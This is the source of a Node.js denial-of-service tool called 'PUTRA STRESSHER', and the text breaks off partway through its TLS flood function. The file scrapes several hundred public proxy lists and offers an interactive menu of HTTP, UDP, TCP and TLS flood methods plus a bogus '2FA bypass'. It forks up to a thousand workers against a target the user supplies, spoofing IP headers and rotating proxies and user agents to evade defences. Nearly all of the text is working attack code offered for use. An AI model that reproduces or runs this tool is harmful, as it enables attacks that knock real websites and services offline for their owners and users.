const axios = require("axios");
const { fork } = require("child_process");
const fs = require("fs");
const readline = require("readline");
const https = require("https");
const http = require("http");
const dgram = require("dgram");
const net = require("net");
const tls = require("tls");
const crypto = require("crypto");
const chalk = require("chalk");
const HttpsProxyAgent = require("https-proxy-agent");

let proxyList = [];
let selectedMethod = "flood-high";
let rl;

const userAgents = [
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15",
  "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/121.0",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
  "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
];

const referers = [
  "https://www.google.com/",
  "https://www.bing.com/",
  "https://www.yahoo.com/",
  "https://duckduckgo.com/",
  "https://www.facebook.com/",
  "https://twitter.com/",
  "https://www.instagram.com/",
  "https://www.tiktok.com/",
];

const paths = [
  "/",
  "/login",
  "/search",
  "/profile",
  "/home",
  "/api/data",
  "/about",
  "/contact",
  "/index",
  "/wp-admin",
  "/admin",
  "/user",
  "/product",
  "/cart",
  "/checkout",
  "/blog",
  "/auth",
  "/oauth",
  "/2fa",
  "/verify",
  "/authenticate",
  "/session",
  "/token",
  "/wp-login.php",
  "/backend",
  "/api/auth",
  "/two-factor",
  "/auth/verify",
  "/api/verify",
  "/api/v1/data",
  "/post",
  "/category",
];

const methods = ["GET", "POST", "HEAD", "PUT", "DELETE", "OPTIONS"];

const proxySource = [
  "https://raw.githubusercontent.com/zevtyardt/proxy-list/main/all.txt",
  "https://raw.githubusercontent.com/Zaeem20/FREE_PROXIES_LIST/master/socks5.txt",
  "https://raw.githubusercontent.com/Zaeem20/FREE_PROXIES_LIST/master/socks4.txt",
  "https://raw.githubusercontent.com/Zaeem20/FREE_PROXIES_LIST/master/proxy.txt",
  "https://raw.githubusercontent.com/Zaeem20/FREE_PROXIES_LIST/master/https.txt",
  "https://raw.githubusercontent.com/Zaeem20/FREE_PROXIES_LIST/master/http.txt",
  "https://raw.githubusercontent.com/yogendratamang48/ProxyList/master/proxies.txt",
  "https://raw.githubusercontent.com/yemixzy/proxy-list/master/proxies.txt",
  "https://raw.githubusercontent.com/yemixzy/proxy-list/main/proxies/unchecked.txt",
  "https://raw.githubusercontent.com/Vann-Dev/proxy-list/main/proxies/socks5.txt",
  "https://raw.githubusercontent.com/Vann-Dev/proxy-list/main/proxies/socks4.txt",
  "https://raw.githubusercontent.com/Vann-Dev/proxy-list/main/proxies/https.txt",
  "https://raw.githubusercontent.com/Vann-Dev/proxy-list/main/proxies/http.txt",
  "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/socks5.txt",
  "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/socks4.txt",
  "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/proxylist.txt",
  "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/https.txt",
  "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/http.txt",
  "https://raw.githubusercontent.com/UptimerBot/proxy-list/main/proxies/socks5.txt",
  "https://raw.githubusercontent.com/UptimerBot/proxy-list/main/proxies/socks4.txt",
  "https://raw.githubusercontent.com/UptimerBot/proxy-list/main/proxies/http.txt",
  "https://raw.githubusercontent.com/tuanminpay/live-proxy/master/socks5.txt",
  "https://raw.githubusercontent.com/TuanMinPay/live-proxy/master/socks5.txt",
  "https://raw.githubusercontent.com/tuanminpay/live-proxy/master/socks4.txt",
  "https://raw.githubusercontent.com/TuanMinPay/live-proxy/master/socks4.txt",
  "https://raw.githubusercontent.com/tuanminpay/live-proxy/master/http.txt",
  "https://raw.githubusercontent.com/TuanMinPay/live-proxy/master/http.txt",
  "https://raw.githubusercontent.com/tuanminpay/live-proxy/master/all.txt",
  "https://raw.githubusercontent.com/TuanMinPay/live-proxy/master/all.txt",
  "https://raw.githubusercontent.com/Tsprnay/Proxy-lists/master/proxies/https.txt",
  "https://raw.githubusercontent.com/Tsprnay/Proxy-lists/master/proxies/http.txt",
  "https://raw.githubusercontent.com/Tsprnay/Proxy-lists/master/proxies/all.txt",
  "https://raw.githubusercontent.com/TheSpeedX/SOCKS-List/master/socks5.txt",
  "https://raw.githubusercontent.com/TheSpeedX/SOCKS-List/master/http.txt",
  "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt",
  "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt",
  "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
  "https://raw.githubusercontent.com/sunny9577/proxy-scraper/master/proxies.txt",
  "https://raw.githubusercontent.com/sunny9577/proxy-scraper/master/generated/socks5_proxies.txt",
  "https://raw.githubusercontent.com/sunny9577/proxy-scraper/master/generated/socks4_proxies.txt",
  "https://raw.githubusercontent.com/sunny9577/proxy-scraper/master/generated/http_proxies.txt",
  "https://raw.githubusercontent.com/sunny9577/proxy-scraper/main/proxies.txt",
  "https://raw.githubusercontent.com/sunny9577/proxy-scraper/main/generated/socks5_proxies.txt",
  "https://raw.githubusercontent.com/sunny9577/proxy-scraper/main/generated/socks4_proxies.txt",
  "https://raw.githubusercontent.com/sunny9577/proxy-scraper/main/generated/http_proxies.txt",
  "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks5.txt",
  "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks4.txt",
  "https://raw.githubusercontent.com/shiftytr/proxy-list/master/proxy.txt",
  "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/proxy.txt",
  "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/https.txt",
  "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
  "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/working.txt",
  "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/ultrafast.txt",
  "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/socks5.txt",
  "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/socks4.txt",
  "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/premium.txt",
  "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/new.txt",
  "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/http.txt",
  "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/fast.txt",
  "https://raw.githubusercontent.com/saisuiu/Lionkings-Http-Proxys-Proxies/main/free.txt",
  "https://raw.githubusercontent.com/saisuiu/Lionkings-Http-Proxys-Proxies/main/cnfree.txt",
  "https://raw.githubusercontent.com/RX4096/proxy-list/main/online/socks5.txt",
  "https://raw.githubusercontent.com/RX4096/proxy-list/main/online/socks4.txt",
  "https://raw.githubusercontent.com/RX4096/proxy-list/main/online/https.txt",
  "https://raw.githubusercontent.com/RX4096/proxy-list/main/online/http.txt",
  "https://raw.githubusercontent.com/rx443/proxy-list/main/online/https.txt",
  "https://raw.githubusercontent.com/rx443/proxy-list/main/online/http.txt",
  "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS5_RAW.txt",
  "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS4_RAW.txt",
  "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt",
  "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTP_RAW.txt",
  "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies_anonymous/socks5.txt",
  "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies_anonymous/socks4.txt",
  "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies_anonymous/http.txt",
  "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies/socks5.txt",
  "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies/socks4.txt",
  "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies/http.txt",
  "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks5.txt",
  "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks4.txt",
  "https://raw.githubusercontent.com/prxchk/proxy-list/main/https.txt",
  "https://raw.githubusercontent.com/prxchk/proxy-list/main/http.txt",
  "https://raw.githubusercontent.com/prxchk/proxy-list/main/all.txt",
  "https://raw.githubusercontent.com/ProxyScraper/ProxyScraper/main/socks5.txt",
  "https://raw.githubusercontent.com/ProxyScraper/ProxyScraper/main/socks4.txt",
  "https://raw.githubusercontent.com/ProxyScraper/ProxyScraper/main/http.txt",
  "https://raw.githubusercontent.com/proxylist-to/proxy-list/main/socks5.txt",
  "https://raw.githubusercontent.com/proxylist-to/proxy-list/main/socks4.txt",
  "https://raw.githubusercontent.com/proxylist-to/proxy-list/main/http.txt",
  "https://raw.githubusercontent.com/proxy4parsing/proxy-list/main/https.txt",
  "https://raw.githubusercontent.com/proxy4parsing/proxy-list/main/http.txt",
  "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/http/data.txt",
  "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/all/data.txt",
  "https://raw.githubusercontent.com/opsxcq/proxy-list/master/list.txt",
  "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/xResults/RAW.txt",
  "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/xResults/old-data/Proxies.txt",
  "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/socks5/socks5.txt",
  "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/socks4/socks4.txt",
  "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/https/https.txt",
  "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/http/http.txt",
  "https://raw.githubusercontent.com/ObcbO/getproxy/master/socks5.txt",
  "https://raw.githubusercontent.com/ObcbO/getproxy/master/socks4.txt",
  "https://raw.githubusercontent.com/ObcbO/getproxy/master/https.txt",
  "https://raw.githubusercontent.com/ObcbO/getproxy/master/http.txt",
  "https://raw.githubusercontent.com/ObcbO/getproxy/master/file/socks5.txt",
  "https://raw.githubusercontent.com/ObcbO/getproxy/master/file/socks4.txt",
  "https://raw.githubusercontent.com/ObcbO/getproxy/master/file/https.txt",
  "https://raw.githubusercontent.com/ObcbO/getproxy/master/file/http.txt",
  "https://raw.githubusercontent.com/mython-dev/free-proxy-4000/main/proxy-4000.txt",
  "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/socks5.txt",
  "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/socks4.txt",
  "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/https.txt",
  "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/http.txt",
  "https://raw.githubusercontent.com/mrMarble/proxy-list/main/all.txt",
  "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies_anonymous/socks5.txt",
  "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies_anonymous/socks4.txt",
  "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies_anonymous/http.txt",
  "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks5.txt",
  "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks4.txt",
  "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/https.txt",
  "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
  "https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks5.txt",
  "https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks4.txt",
  "https://raw.githubusercontent.com/mmpx12/proxy-list/master/https.txt",
  "https://raw.githubusercontent.com/mmpx12/proxy-list/master/http.txt",
  "https://raw.githubusercontent.com/miyukii-chan/proxy-list/master/proxies/http.txt",
  "https://raw.githubusercontent.com/mertguvencli/http-proxy-list/main/proxy-list/data.txt",
  "https://raw.githubusercontent.com/manuGMG/proxy-365/main/SOCKS5.txt",
  "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies.txt",
  "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-socks5.txt",
  "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-socks4.txt",
  "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-https.txt",
  "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-http.txt",
  "https://raw.githubusercontent.com/j0rd1s3rr4n0/api/main/proxy/http.txt",
  "https://raw.githubusercontent.com/ItzRazvyy/ProxyList/main/socks5.txt",
  "https://raw.githubusercontent.com/ItzRazvyy/ProxyList/main/socks4.txt",
  "https://raw.githubusercontent.com/ItzRazvyy/ProxyList/main/https.txt",
  "https://raw.githubusercontent.com/ItzRazvyy/ProxyList/main/http.txt",
  "https://raw.githubusercontent.com/im-razvan/proxy_list/main/socks5",
  "https://raw.githubusercontent.com/im-razvan/proxy_list/main/http.txt",
  "https://raw.githubusercontent.com/HyperBeats/proxy-list/main/socks5.txt",
  "https://raw.githubusercontent.com/HyperBeats/proxy-list/main/socks4.txt",
  "https://raw.githubusercontent.com/HyperBeats/proxy-list/main/https.txt",
  "https://raw.githubusercontent.com/HyperBeats/proxy-list/main/http.txt",
  "https://raw.githubusercontent.com/hookzof/socks5_list/master/proxy.txt",
  "https://raw.githubusercontent.com/hendrikbgr/Free-Proxy-Repo/master/proxy_list.txt",
  "https://raw.githubusercontent.com/fate0/proxylist/master/proxy.list",
  "https://raw.githubusercontent.com/fahimscirex/proxybd/master/proxylist/socks4.txt",
  "https://raw.githubusercontent.com/fahimscirex/proxybd/master/proxylist/http.txt",
  "https://raw.githubusercontent.com/ErcinDedeoglu/proxies/main/proxies/socks5.txt",
  "https://raw.githubusercontent.com/ErcinDedeoglu/proxies/main/proxies/socks4.txt",
  "https://raw.githubusercontent.com/ErcinDedeoglu/proxies/main/proxies/https.txt",
  "https://raw.githubusercontent.com/ErcinDedeoglu/proxies/main/proxies/http.txt",
  "https://raw.githubusercontent.com/enseitankado/proxine/main/proxy/socks5.txt",
  "https://raw.githubusercontent.com/enseitankado/proxine/main/proxy/socks4.txt",
  "https://raw.githubusercontent.com/enseitankado/proxine/main/proxy/https.txt",
  "https://raw.githubusercontent.com/enseitankado/proxine/main/proxy/http.txt",
  "https://raw.githubusercontent.com/elliottophellia/yakumo/master/results/socks5/global/socks5_checked.txt",
  "https://raw.githubusercontent.com/elliottophellia/yakumo/master/results/socks4/global/socks4_checked.txt",
  "https://raw.githubusercontent.com/elliottophellia/yakumo/master/results/mix_checked.txt",
  "https://raw.githubusercontent.com/elliottophellia/yakumo/master/results/http/global/http_checked.txt",
  "https://raw.githubusercontent.com/dunno10-a/proxy/main/proxies/socks5.txt",
  "https://raw.githubusercontent.com/dunno10-a/proxy/main/proxies/socks4.txt",
  "https://raw.githubusercontent.com/dunno10-a/proxy/main/proxies/https.txt",
  "https://raw.githubusercontent.com/dunno10-a/proxy/main/proxies/http.txt",
  "https://raw.githubusercontent.com/dunno10-a/proxy/main/proxies/all.txt",
  "https://raw.githubusercontent.com/Daesrock/XenProxy/main/socks5.txt",
  "https://raw.githubusercontent.com/Daesrock/XenProxy/main/socks4.txt",
  "https://raw.githubusercontent.com/Daesrock/XenProxy/main/proxylist.txt",
  "https://raw.githubusercontent.com/Daesrock/XenProxy/main/https.txt",
  "https://raw.githubusercontent.com/crackmag/proxylist/proxy/proxy.list",
  "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list.txt",
  "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
  "https://raw.githubusercontent.com/casals-ar/proxy-list/main/socks5",
  "https://raw.githubusercontent.com/casals-ar/proxy-list/main/socks4",
  "https://raw.githubusercontent.com/casals-ar/proxy-list/main/https",
  "https://raw.githubusercontent.com/casals-ar/proxy-list/main/http",
  "https://raw.githubusercontent.com/caliphdev/Proxy-List/master/http.txt",
  "https://raw.githubusercontent.com/caliphdev/Proxy-List/main/socks5.txt",
  "https://raw.githubusercontent.com/caliphdev/Proxy-List/main/http.txt",
  "https://raw.githubusercontent.com/BreakingTechFr/Proxy_Free/main/proxies/socks5.txt",
  "https://raw.githubusercontent.com/BreakingTechFr/Proxy_Free/main/proxies/socks4.txt",
  "https://raw.githubusercontent.com/BreakingTechFr/Proxy_Free/main/proxies/https.txt",
  "https://raw.githubusercontent.com/BreakingTechFr/Proxy_Free/main/proxies/http.txt",
  "https://raw.githubusercontent.com/BreakingTechFr/Proxy_Free/main/proxies/all.txt",
  "https://raw.githubusercontent.com/BlackCage/Proxy-Scraper-and-Verifier/main/Proxies/Not_Processed/proxies.txt",
  "https://raw.githubusercontent.com/berkay-digital/Proxy-Scraper/main/proxies.txt",
  "https://raw.githubusercontent.com/B4RC0DE-TM/proxy-list/main/HTTP.txt",
  "https://raw.githubusercontent.com/aslisk/proxyhttps/main/https.txt",
  "https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/socks5_proxies.txt",
  "https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/socks4_proxies.txt",
  "https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/https_proxies.txt",
  "https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/http_proxies.txt",
  "https://raw.githubusercontent.com/andigwandi/free-proxy/main/proxy_list.txt",
  "https://raw.githubusercontent.com/almroot/proxylist/master/list.txt",
  "https://raw.githubusercontent.com/ALIILAPRO/Proxy/main/socks5.txt",
  "https://raw.githubusercontent.com/ALIILAPRO/Proxy/main/http.txt",
  "https://raw.githubusercontent.com/a2u/free-proxy-list/master/free-proxy-list.txt",
  "https://openproxylist.xyz/socks5.txt",
  "https://openproxylist.xyz/socks4.txt",
  "https://openproxylist.xyz/https.txt",
  "https://openproxylist.xyz/http.txt",
  "https://naawy.com/api/public/proxylist/getList/?proxyType=socks5&format=txt",
  "https://naawy.com/api/public/proxylist/getList/?proxyType=socks4&format=txt",
  "https://naawy.com/api/public/proxylist/getList/?proxyType=https&format=txt",
  "https://naawy.com/api/public/proxylist/getList/?proxyType=http&format=txt",
  "https://multiproxy.org/txt_all/proxy.txt",
  "https://api.openproxylist.xyz/socks5.txt",
  "https://api.openproxylist.xyz/socks4.txt",
  "https://api.openproxylist.xyz/http.txt",
  "https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=anonymous",
  "https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all",
  "https://api.proxyscrape.com/v2/?request=displayproxies",
  "https://api.proxyscrape.com/?request=getproxies&proxytype=http&timeout=10000&country=all&ssl=all&anonymity=all",
  "https://api.proxyscrape.com/?request=displayproxies&proxytype=http",
];

async function loadProxiesFromSources() {
  let allProxies = [];
  let loadedSources = 0;

  console.log(chalk.yellow(" Loading proxies from sources...\n"));

  for (const url of proxySource) {
    try {
      const res = await axios.get(url, { timeout: 8000 });
      const lines = res.data.split(/\r?\n/);
      const proxies = lines.filter((line) => line.includes(":"));
      allProxies = [...allProxies, ...proxies];
      loadedSources++;
      process.stdout.write(
        chalk.green(
          `\r Loaded ${loadedSources}/${proxySource.length} sources - Found ${allProxies.length} proxies`,
        ),
      );
    } catch (err) {
      loadedSources++;
    }
  }

  proxyList = [...new Set(allProxies)];
  console.log(chalk.cyan(`\n\n Total unique proxies: ${proxyList.length}\n`));
  showMethodMenu();
}

function showMethodMenu() {
  console.log(chalk.yellow("╔════════════════════════════════════════════╗"));
  console.log(chalk.yellow("║       PUTRA STRESSHER v2.0                 ║"));
  console.log(chalk.yellow("║       POWERED BY: @PutraSex            ║"));
  console.log(chalk.yellow("╚════════════════════════════════════════════╝\n"));

  console.log(chalk.cyan(" AVAILABLE METHODS:"));
  console.log(chalk.white("[1] flood-http         - HTTP Flood"));
  console.log(chalk.white("[2] flood-udp          - UDP Flood"));
  console.log(chalk.white("[3] flood-tcp          - TCP Flood"));
  console.log(chalk.white("[4] flood-tls          - TLS Attack"));
  console.log(chalk.white("[5] bypass-2fa         - 2FA Bypass"));
  console.log(chalk.white("[6] flood-high         - Mixed Attack"));
  console.log(chalk.white("[7] tls-vip            - VIP TLS"));
  console.log(chalk.white("[8] tls-attack         - Advanced TLS"));

  rl.question(chalk.green("\n Input method (1-8): "), (methodInput) => {
    const methodMap = {
      1: "flood-http",
      2: "flood-udp",
      3: "flood-tcp",
      4: "flood-tls",
      5: "bypass-2fa",
      6: "flood-high",
      7: "tls-vip",
      8: "tls-attack",
    };

    selectedMethod = methodMap[methodInput] || "flood-high";
    console.log(chalk.cyan(`\n Selected: ${selectedMethod}\n`));

    rl.question(chalk.green(" Target URL: "), (targetInput) => {
      const target = targetInput.trim();
      try {
        new URL(target);
      } catch (e) {
        console.log(chalk.red(" URL invalid!"));
        process.exit(1);
      }

      rl.question(chalk.green(" Threads (1-1000): "), (threadsInput) => {
        const numThreads = parseInt(threadsInput);

        rl.question(chalk.green(" Duration (seconds): "), (durationInput) => {
          const duration = parseInt(durationInput);

          rl.question(
            chalk.green(" Target requests per thread: "),
            (targetPerThreadInput) => {
              const targetPerThread = parseInt(targetPerThreadInput);
              rl.close();

              console.log(
                chalk.green(
                  `\n Attacking ${target} with ${numThreads} threads for ${duration}s`,
                ),
              );

              let completedRequests = 0;
              const workers = [];
              const startTime = Date.now();
              const attackEndTime = startTime + duration * 1000;
              const totalTarget = numThreads * targetPerThread;

              const progressInterval = setInterval(() => {
                const percentage = Math.floor(
                  (completedRequests / totalTarget) * 100,
                );
                const progressBar = [];
                for (let i = 0; i < 20; i++) {
                  progressBar.push(i < Math.floor(percentage / 5) ? "█" : "░");
                }
                console.log(
                  chalk.green(
                    `\n${percentage}% [${progressBar.join("")}] ${completedRequests}/${totalTarget}`,
                  ),
                );

                if (percentage >= 100 || Date.now() >= attackEndTime) {
                  console.log(
                    chalk.green(
                      `\n Attack completed! Total requests: ${completedRequests}`,
                    ),
                  );
                  workers.forEach((w) => w.kill());
                  clearInterval(progressInterval);
                  process.exit(0);
                }
              }, 1000);

              for (let i = 0; i < numThreads; i++) {
                const worker = fork(__filename, [
                  "thread",
                  target,
                  selectedMethod,
                  targetPerThread,
                  i,
                  duration,
                ]);
                worker.on("message", (msg) => {
                  if (msg && msg.type === "request") completedRequests++;
                });
                worker.on("exit", () => {
                  if (Date.now() < attackEndTime) {
                    workers.push(
                      fork(__filename, [
                        "thread",
                        target,
                        selectedMethod,
                        targetPerThread,
                        i,
                        duration,
                      ]),
                    );
                  }
                });
                workers.push(worker);
              }
            },
          );
        });
      });
    });
  });
}

function randomFrom(arr) {
  return arr[Math.floor(Math.random() * arr.length)];
}

function randomIP() {
  return Array(4)
    .fill(0)
    .map(() => Math.floor(Math.random() * 256))
    .join(".");
}

function randomQuery() {
  return `?id=${Math.floor(Math.random() * 999999)}&rand=${Math.random().toString(36).slice(2, 8)}`;
}

function randomPath() {
  return randomFrom(paths);
}

function generate2FACookie() {
  return Buffer.from(
    JSON.stringify({
      token: crypto.randomBytes(32).toString("hex"),
      verified: true,
      twofa_bypass: true,
    }),
  ).toString("base64");
}

function generateAuthHeaders() {
  return {
    Authorization: `Bearer ${crypto.randomBytes(32).toString("hex")}`,
    "X-2FA-Bypass": "true",
    "X-Forwarded-For": randomIP(),
    "CF-Connecting-IP": randomIP(),
  };
}

const keepAliveAgentHttp = new http.Agent({
  keepAlive: true,
  maxSockets: Infinity,
});
const keepAliveAgentHttps = new https.Agent({
  keepAlive: true,
  maxSockets: Infinity,
  rejectUnauthorized: false,
});

// UPDATED: HTTP Flood with new logic
async function floodHTTP(target, threadId, targetPerThread) {
  for (let i = 0; i < targetPerThread; i++) {
    try {
      const userAgent = randomFrom(userAgents);
      const referer = randomFrom(referers);
      const spoofIP = randomIP();
      const proxy = proxyList.length > 0 ? randomFrom(proxyList) : null;
      const method = randomFrom(methods);
      const path = randomPath();

      const headers = {
        "User-Agent": userAgent,
        Accept:
          "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
        "Accept-Encoding": "gzip, deflate",
        "Accept-Language": "en-US,en;q=0.9",
        Referer: referer,
        DNT: "1",
        "Upgrade-Insecure-Requests": "1",
        Connection: "keep-alive",
        "Cache-Control": "no-cache",
        Pragma: "no-cache",
        "X-Forwarded-For": spoofIP,
        "X-Real-IP": spoofIP,
        Forwarded: `for=${spoofIP};by=${spoofIP};host=${new URL(target).hostname}`,
        Host: new URL(target).hostname,
      };

      let options = {
        headers,
        timeout: 7000,
        httpAgent: keepAliveAgentHttp,
        httpsAgent: keepAliveAgentHttps,
        method,
        maxRedirects: 5,
        validateStatus: () => true,
      };

      if (proxy) {
        try {
          const agent = new HttpsProxyAgent(proxy);
          options.httpAgent = agent;
          options.httpsAgent = agent;
        } catch {}
      }

      const url = target + path + randomQuery();

      let res;
      if (method === "POST") {
        res = await axios.post(
          url,
          { key: "value", data: randomQuery() },
          options,
        );
      } else if (method === "HEAD") {
        res = await axios.head(url, options);
      } else if (
        method === "PUT" ||
        method === "DELETE" ||
        method === "OPTIONS"
      ) {
        res = await axios({ ...options, url, method });
      } else {
        res = await axios.get(url, options);
      }

      if (process.send) process.send({ type: "request", threadId });
      console.log(
        chalk.green(
          `[HTTP] Thread ${threadId} sent ${method} ${path} - Response [${res.status}]`,
        ),
      );
    } catch (err) {
      if (process.send) process.send({ type: "request", threadId });
      console.log(
        chalk.green(
          `[HTTP] Thread ${threadId} sent - Response [${err.response?.status || err.code || "ERR"}]`,
        ),
      );
    }
  }
}

async function floodUDP(target, threadId, targetPerThread) {
  try {
    const parsed = new URL(target);
    const host = parsed.hostname;
    const port = parsed.port || 80;

    for (let i = 0; i < targetPerThread; i++) {
      const client = dgram.createSocket("udp4");
      const payload = Buffer.from(crypto.randomBytes(1024));

      client.send(payload, 0, payload.length, port, host, (err) => {
        if (!err) {
          console.log(
            chalk.cyan(`[UDP] Thread ${threadId} sent ${payload.length} bytes`),
          );
          if (process.send) process.send({ type: "request", threadId });
        }
        client.close();
      });
    }
  } catch (err) {}
}

async function floodTCP(target, threadId, targetPerThread) {
  try {
    const parsed = new URL(target);
    const host = parsed.hostname;
    const port = parsed.port || 80;

    for (let i = 0; i < targetPerThread; i++) {
      const socket = new net.Socket();

      socket.connect(port, host, () => {
        const request = `GET ${randomPath()}${randomQuery()} HTTP/1.1\r\nHost: ${host}\r\nUser-Agent: ${randomFrom(userAgents)}\r\nConnection: keep-alive\r\n\r\n`;
        socket.write(request);
        console.log(chalk.magenta(`[TCP] Thread ${threadId} connected`));
        if (process.send) process.send({ type: "request", threadId });
      });

      socket.setTimeout(1000);
      socket.on("timeout", () => socket.destroy());
      socket.on("error", () => {});
      setTimeout(() => socket.destroy(), 2000);
    }
  } catch (err) {}
}

async function floodTLS(target, threadId, targetPerThread) {
  try {
    const parsed = new URL(target);
    const host = parsed.hostname;
    const port = parsed.port || 443;

    for (let i = 0; i < targetPerThread; i++) {
      const tlsOptions = {
        host: host,
        port: port,
        rejectUnauthorized: false,
        servername: host,
        ciphers:
          "ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-AES256-GCM-SHA384:DHE-RSA-AES128-GCM-SHA256:DHE-DSS-AES128-GCM-SHA256:kEDH+AESGCM:ECDHE-RSA-AES128-SHA256:ECDHE-ECDSA-AES128-SHA256:ECDHE-RSA-AES128-SHA:ECDHE-ECDSA-AES128-SHA:ECDHE-RSA-AES256-SHA384:ECDHE-ECDSA-AES256-SHA384:ECDHE-RSA-AES256-SHA:ECDHE-ECDSA-AES256-SHA:DHE-RSA-AES128-SHA256:DHE-RSA-AES128-SHA:DHE-DSS-AES128-SHA256:DHE-RSA-AES256-SHA256:DHE-DSS-AES256-SHA:DHE-RSA-AES256-SHA:AES128-GCM-SHA256:AES256-GCM-SHA384:AES128-SHA256:AES256-SHA256:AES128-SHA:AES256-SHA:AES:CAMELLIA:DES-CBC3-SHA:!aNULL:!eNULL:!EXPORT:!DES:!RC4:!MD5:!PSK:!aECDH:!EDH-DSS-DES-CBC3-SHA:!EDH-RSA-DES-CBC3-SHA:!KRB5-DES-CBC3-SHA",
        secureProtocol: "TLS_method",
        secureOptions:
          crypto.constants.SSL_OP_NO_SSLv2 |
          crypto.constants.SSL_OP_NO_SSLv3 |
          crypto.constants.SSL_OP_NO_TLSv1 |
          crypto.constants.SSL_OP_NO_TLSv1_1,
        sessionTimeout: 10,
      };

      const socket = tls.connect(port, host, tlsOptions, () => {
        if (socket.authorized || !socket.authorizationError) {
          const request = `GET ${randomPath()}${randomQuery()} HTTP/1.1\r\nHost: ${host}\r\nUser-Agent: ${randomFrom(userAgents)}\r\nConnection: keep-alive\r\n\r\n`;
          socket.write(request);
          console.log(
